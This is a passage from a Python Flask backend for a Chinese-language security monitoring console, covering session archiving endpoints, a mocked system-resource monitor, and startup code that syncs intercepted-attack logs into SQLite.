            'started_at': sess['started_at'], 'ended_at': sess['ended_at'],
            'status': sess['status'], 'note': sess['note'],
            'total_attacks': stats['total_attacks'],
            'blocked_count': stats['blocked_count'],
            'type_dist': _loads(stats['type_dist_json']),
            'ip_dist': _loads(stats['ip_dist_json']),
            'region_dist': _loads(stats['region_dist_json']),
            'layer_dist': _loads(stats['layer_dist_json']),
            'severity_dist': _loads(stats['severity_dist_json']),
            'events': _loads(stats['events_json']),
        }})

    return jsonify({'code': 200, 'data': {
        'id': sess['id'], 'title': sess['title'],
        'started_at': sess['started_at'], 'ended_at': sess['ended_at'],
        'status': sess['status'], 'note': sess['note'],
        'total_attacks': sess['total_attacks'],
        'blocked_count': sess['blocked_count'],
        'type_dist': _loads(sess['type_dist_json']),
        'ip_dist': _loads(sess['ip_dist_json']),
        'region_dist': _loads(sess['region_dist_json']),
        'layer_dist': _loads(sess['layer_dist_json']),
        'severity_dist': _loads(sess['severity_dist_json']),
        'events': _loads(sess['events_json']),
    }})


@app.route('/api/history/archive', methods=['POST'])
@login_required
def api_archive_now():
    """手动归档当前会话（页面按钮触发）。"""
    ok = archive_current_session('控制台手动归档')
    if ok:
        audit_log('归档', '手动归档当前防护会话')
        # 归档后立即开启一个新会话，保证后续记录不中断
        new_id = start_run_session()
        return jsonify({'code': 200, 'msg': '当前会话已归档，并开启新会话',
                        'data': {'new_session_id': new_id}})
    return jsonify({'code': 400, 'msg': '没有可归档的运行会话'}), 400


# ============================================================================
# 模拟 psutil 模块（避免外部依赖）
# ============================================================================
class psutil_mock:
    """模拟系统资源监控"""
    @staticmethod
    def cpu_percent():
        return random.uniform(10, 50)

    @staticmethod
    def virtual_memory():
        class Mem:
            percent = random.uniform(30, 70)
        return Mem()

    @staticmethod
    def disk_usage(path):
        class Disk:
            percent = random.uniform(20, 55)
        return Disk()


# ============================================================================
# 主函数
# ============================================================================
if __name__ == '__main__':
    # CLI：关闭脚本调用 "python app.py --archive" 归档当前会话后退出，不启动 Web。
    if '--archive' in sys.argv:
        init_db()
        _ok = archive_current_session()
        if _ok:
            print('[归档] 本次防护信息已保存到历史记录')
        else:
            print('[归档] 无运行中的会话需要归档（可能已归档）')
        sys.exit(0)

    # 初始化数据库
    init_db()
    # 收尾上次异常退出残留的会话，再开启本次运行会话（必须在日志增量同步之前）。
    _stale = finalize_stale_sessions()
    if _stale:
        logger.info(f'已自动补归档 {_stale} 个上次未正常关闭的会话')
    start_run_session()
    # 进程正常退出时兜底归档（Stop-Process -Force 强杀不保证触发，故停止脚本仍会显式调用）。
    import atexit
    atexit.register(lambda: archive_current_session())
    # 不再自动生成模拟攻击日志：攻击日志只记录 L1/L2/L3 真实拦截到的攻击，
    # 由 ingest_real_logs.py 从三层容器真实运行日志同步，保证管控中心展示的是正式记录。
    # generate_mock_data()

    # 真实攻击日志近实时同步：启动时先全量对齐一次 L1 真实拦截，随后后台守护线程
    # 每 5 秒增量采集新出现的拦截，使攻击发生数秒内即出现在管控界面。
    def _start_real_time_ingest():
        try:
            import ingest_real_logs as ing
            import sqlite3 as _sq
            # 启动时只做“增量补齐”，绝不 DELETE 历史攻击日志。
            # 攻击记录永久落盘在本 SQLite，不依赖 L1 容器当前的 docker logs
            # （系统重启 / 容器重建后容器日志会重置，若先清空再重灌就会丢历史）。
            added = ing.sync_incremental()
            _c = _sq.connect(ing.DB_PATH)
            total = _c.execute('SELECT COUNT(*) FROM attack_logs').fetchone()[0]
            _c.close()
            logger.info(f"已增量对齐 L1 真实攻击日志，本次新增 {added} 条，累计保留 {total} 条")

            def _loop():
                while True:
                    time.sleep(5)
                    try:
                        added = ing.sync_incremental()
                        if added:
                            logger.info(f"实时同步：新增 {added} 条真实拦截记录")
                    except Exception as exc:  # noqa: BLE001
                        logger.warning(f"增量同步本轮跳过: {exc}")

            threading.Thread(target=_loop, daemon=True).start()
        except Exception as exc:  # noqa: BLE001
            logger.warning(f"真实攻击日志采集器启动跳过: {exc}")

    _start_real_time_ingest()

    logger.info("=" * 60)
    logger.info("  望哨 管控中心启动")
    logger.info("=" * 60)
    logger.info(f"  访问地址: http://{BIND_HOST}:{BIND_PORT}")
    logger.info(f"  登录账号: {DEFAULT_USERNAME}（密码由 BS_ADMIN_PASSWORD 提供，未设置则首次启动随机生成并打印在日志中）")
    logger.info("=" * 60)

    # 回环模式下额外监听 IPv6(::1)，避免浏览器把 localhost 解析到 ::1 时拒绝连接。
    # 容器/对外模式（0.0.0.0）只监听 IPv4，由端口映射与反向代理负责访问控制。
    if BIND_HOST in ('127.0.0.1', 'localhost', '::1'):
        try:
            from werkzeug.serving import make_server
            _srv6 = make_server('::1', BIND_PORT, app, threaded=True)
            threading.Thread(target=_srv6.serve_forever, daemon=True).start()
        except Exception:
            pass
    app.run(host=BIND_HOST, port=BIND_PORT, debug=False, threaded=True)
